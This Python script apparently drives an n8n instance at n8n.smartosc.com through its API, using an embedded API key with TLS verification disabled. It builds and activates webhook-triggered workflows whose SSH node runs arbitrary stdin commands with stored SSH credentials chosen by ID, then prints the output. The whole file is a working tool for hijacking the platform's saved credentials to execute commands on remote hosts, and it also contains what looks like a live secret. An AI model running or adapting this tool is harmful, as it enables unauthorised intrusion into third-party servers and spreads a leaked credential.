import json, os, sys, time, urllib.request, urllib.error, ssl

KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiI1ZmFhMjYyMS1hMjUzLTQ1YTUtOTRjMy0wMDk4YzRlNGE4NzkiLCJpc3MiOiJuOG4iLCJhdWQiOiJwdWJsaWMtYXBpIiwianRpIjoiYjRmYmYyODgtZjQwNi00ZjUxLWIwM2MtZWZhYTU0YmY3ZjNmIiwiaWF0IjoxNzgxMDU5NjE1fQ.9l2hwE5_VHxxlVSSLLHQC3FjEMy-Pog4qxlmD0l2Vsk"
BASE = "https://n8n.smartosc.com/api/v1"
WEB = "https://n8n.smartosc.com"
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/124.0 Safari/537.36'
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
HDRS = {'X-N8N-API-KEY': KEY, 'Content-Type': 'application/json', 'Accept': 'application/json', 'User-Agent': UA}

def req(m, p, b=None, timeout=40):
    d = json.dumps(b).encode() if b is not None else None
    r = urllib.request.Request(BASE + p, data=d, method=m, headers=HDRS)
    try:
        x = urllib.request.urlopen(r, timeout=timeout, context=ctx); return x.status, x.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e: return e.code, e.read().decode('utf-8', 'replace')[:300]
    except Exception as e: return 0, str(e)[:200]

def build(cmd, cid, cname, ctype, hook):
    return {'name': 'i82639-ssh-' + cid, 'nodes': [
        {'parameters': {'path': hook, 'httpMethod': 'GET', 'responseMode': 'lastNode', 'options': {}},
         'name': 'Hook', 'type': 'n8n-nodes-base.webhook', 'typeVersion': 2, 'webhookId': hook, 'position': [0, 0]},
        {'parameters': {'command': cmd}, 'name': 'SSH', 'type': 'n8n-nodes-base.ssh', 'typeVersion': 1,
         'position': [240, 0], 'credentials': {ctype: {'id': cid, 'name': cname}}}],
        'connections': {'Hook': {'main': [[{'node': 'SSH', 'type': 'main', 'index': 0}]]}}, 'settings': {'executionOrder': 'v1'}}

def main():
    cid = sys.argv[1]; cname = sys.argv[2]; ctype = sys.argv[3] if len(sys.argv) > 3 else 'sshPassword'
    hook = 'i82639s' + cid[:8].lower().replace('_', '')  # sanitize
    hook = ''.join(c for c in hook if c.isalnum())
    widf = '/root/i82639/wf_' + cid + '.txt'
    cmd = sys.stdin.read()
    wid = None
    if os.path.exists(widf):
        wid = open(widf).read().strip()
        sc, t = req('PUT', '/workflows/' + wid, build(cmd, cid, cname, ctype, hook))
        if sc != 200: wid = None
    if not wid:
        sc, t = req('POST', '/workflows', build(cmd, cid, cname, ctype, hook))
        if sc not in (200, 201): print('POSTFAIL', sc, t[:200]); return
        wid = json.loads(t)['id']; open(widf, 'w').write(wid)
    for i in range(3):
        sc, t = req('POST', '/workflows/%s/activate' % wid, {})
        if sc in (200, 201): break
        time.sleep(2)
    for i in range(2):
        try:
            r = urllib.request.Request(WEB + '/webhook/' + hook, headers={'User-Agent': UA})
            x = urllib.request.urlopen(r, timeout=120, context=ctx)
            print(x.read().decode('utf-8', 'replace')[:8000]); return
        except urllib.error.HTTPError as e:
            print('WH', e.code, e.read().decode('utf-8', 'replace')[:200]); time.sleep(2)
        except Exception as e:
            print('WHERR', str(e)[:150]); time.sleep(2)

if __name__ == '__main__':
    main()
